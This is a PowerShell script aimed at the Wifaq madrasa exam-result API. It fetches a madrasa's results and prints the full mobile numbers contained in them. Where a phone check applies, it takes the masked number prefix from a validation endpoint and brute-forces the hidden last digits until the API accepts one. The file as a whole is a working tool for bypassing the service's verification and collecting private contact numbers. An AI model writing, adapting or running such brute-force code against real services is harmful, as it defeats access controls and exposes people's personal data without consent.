# wifaq.ps1
# PowerShell script to find a madrasha-wise result from the Wifaq API.
#
# Strategy (matches the website's behaviour):
#   1. Try the result directly (no mobile). For most years the API returns
#      the full result without any mobile verification.
#   2. Only if that returns nothing, fall back to the masked-mobile path and
#      brute-force the last digits.

Clear-Host

Write-Host "=====================================" -ForegroundColor Cyan
Write-Host "   Madrasha Result Finder" -ForegroundColor Cyan
Write-Host "=====================================" -ForegroundColor Cyan
Write-Host ""

# ---- Marhala -> class number helper ----
# class number = the marhala's position in the official site dropdown.
$marhalas = [ordered]@{
    1 = "তাকমীল (Takmil)"
    2 = "ফযীলত (Fazilat)"
    3 = "সানাবিয়া উলিয়া (Sanabiya Ulya)"
    4 = "সানাবিয়া (Sanabiya)"
    5 = "মুতাওয়াসসিতা (Mutawassita)"
    6 = "ইবতিদাইয়া (Ibtidaiyyah)"
    7 = "তাহফিজুল কুরআন (Tahfizul Quran)"
    8 = "ইলমুত তাজবীদ ওয়াল কিরাআত (Ilmut Tajwid wal Qiraat)"
}

Write-Host "Class numbers (মারহালা):" -ForegroundColor Yellow
foreach ($key in $marhalas.Keys) {
    Write-Host ("  {0} = {1}" -f $key, $marhalas[$key])
}
Write-Host ""

# ---- Prompt user for input ----
$melhaq = Read-Host "Enter melhaq (e.g. g-1/1473)"
$class  = Read-Host "Enter class number from the list above (e.g. 6)"
$years  = Read-Host "Enter year (e.g. 2026)"

if ($marhalas.Contains([int]$class)) {
    Write-Host ("Selected marhala: {0}" -f $marhalas[[int]$class]) -ForegroundColor Green
}

Write-Host ""

# URL-encode melhaq
$encodedMelhaq = [System.Uri]::EscapeDataString($melhaq)

# ---- helper: does a result response carry real data? ----
function Test-HasData {
    param($resp)

    if ($null -eq $resp) { return $false }
    if ($null -eq $resp.data) { return $false }

    if ($resp.data -is [System.Array]) {
        return $resp.data.Count -gt 0
    }
    elseif ($resp.data -is [string]) {
        return -not [string]::IsNullOrWhiteSpace($resp.data)
    }
    else {
        return $true
    }
}

# ---- helper: show what the API actually returned (self-verifying) ----
# The API echoes the real marhala label and year in each record, so you can
# see whether they match what you selected, even if numbering ever changed.
function Show-ResultInfo {
    param($resp)

    $first = $null
    if ($resp.data -is [System.Array] -and $resp.data.Count -gt 0) {
        $first = $resp.data[0]
    }
    if ($null -eq $first) { return }

    $name = if ($first.madrasha_bn) { $first.madrasha_bn } else { $first.madrasha }
    Write-Host ""
    Write-Host ("  Madrasha : {0}" -f $name)
    Write-Host ("  Marhala  : {0}  (you sent class {1})" -f $first.class, $class) -ForegroundColor Cyan
    Write-Host ("  Year     : {0}" -f $first.years)
    Write-Host ("  Students : {0}" -f $resp.data.Count)

    # The result already contains the full mobile number, so no brute-force
    # of the last digits is needed when the direct result is available.
    $mobiles = @($resp.data | ForEach-Object { $_.mobile } | Where-Object { $_ } | Select-Object -Unique)
    if ($mobiles.Count -gt 0) {
        Write-Host ("  Mobile   : {0}" -f ($mobiles -join ', ')) -ForegroundColor Green
    }
}

# ---- helper: call the result API (mobile optional) ----
function Get-Result {
    param([string]$mobile)

    $url = "https://api.wifaqresult.com/madrasha-result?melhaq=$encodedMelhaq&class=$class&years=$years"
    if ($mobile) { $url += "&mobile=$mobile" }

    try {
        return Invoke-RestMethod -Uri $url -Method Get -ErrorAction Stop
    }
    catch {
        return $null
    }
}

# ================= Step 1: try the result directly =================
Write-Host "Fetching result..." -ForegroundColor Yellow
Write-Host ""

$direct = Get-Result -mobile $null

if (Test-HasData $direct) {
    Write-Host "=====================================" -ForegroundColor Green
    Write-Host "  SUCCESS (no mobile number needed)" -ForegroundColor Green
    Write-Host "=====================================" -ForegroundColor Green
    Write-Host "This result was available directly without the last digits." -ForegroundColor Green
    Show-ResultInfo $direct
    Write-Host ""
    Read-Host "Press Enter to exit"
    exit
}

# ================= Step 2: validation + brute-force =================
Write-Host "Direct result not available. Checking mobile validation..." -ForegroundColor Yellow

$validationUrl = "https://api.wifaqresult.com/madrasha-validation?melhaq=$encodedMelhaq&class=$class&years=$years"
try {
    $validationResponse = Invoke-RestMethod -Uri $validationUrl -Method Get -ErrorAction Stop
}
catch {
    Write-Host "ERROR: Failed to reach validation API" -ForegroundColor Red
    Write-Host $_.Exception.Message -ForegroundColor Red
    Read-Host "Press Enter to exit"
    exit
}

# Look for a masked prefix (digits followed by one or more X) anywhere.
$validationText = ($validationResponse | ConvertTo-Json -Depth 10)

$mobilePrefix = $null
$maskLength   = 2
if ($validationText -match '([0-9]{6,})(X+)') {
    $mobilePrefix = $matches[1]
    $maskLength   = $matches[2].Length
}

if (-not $mobilePrefix) {
    Write-Host ""
    Write-Host "No result found for this melhaq / class / year." -ForegroundColor Red
    Read-Host "Press Enter to exit"
    exit
}

$maskMax = [math]::Pow(10, $maskLength) - 1
Write-Host ("Mobile prefix found: {0}{1}" -f $mobilePrefix, ('X' * $maskLength)) -ForegroundColor Green
Write-Host ("Trying all last {0} digits (0 - {1})..." -f $maskLength, $maskMax) -ForegroundColor Yellow
Write-Host ""

$found = $false
$fmt   = "{0:D$maskLength}"

for ($i = 0; $i -le $maskMax; $i++) {

    $suffix = $fmt -f $i
    $mobile = "$mobilePrefix$suffix"

    Write-Host "Trying $mobile ..."

    $response = Get-Result -mobile $mobile

    if (Test-HasData $response) {
        Write-Host ""
        Write-Host "=====================================" -ForegroundColor Green
        Write-Host "  SUCCESS!" -ForegroundColor Green
        Write-Host "  Full Mobile: $mobile" -ForegroundColor Green
        Write-Host "  Correct last $maskLength digits: $suffix" -ForegroundColor Green
        Write-Host "=====================================" -ForegroundColor Green
        Show-ResultInfo $response
        $found = $true
        break
    }
}

if (-not $found) {
    Write-Host ""
    Write-Host "No matching mobile number found after trying all combinations." -ForegroundColor Red
}

Write-Host ""
Read-Host "Press Enter to exit"
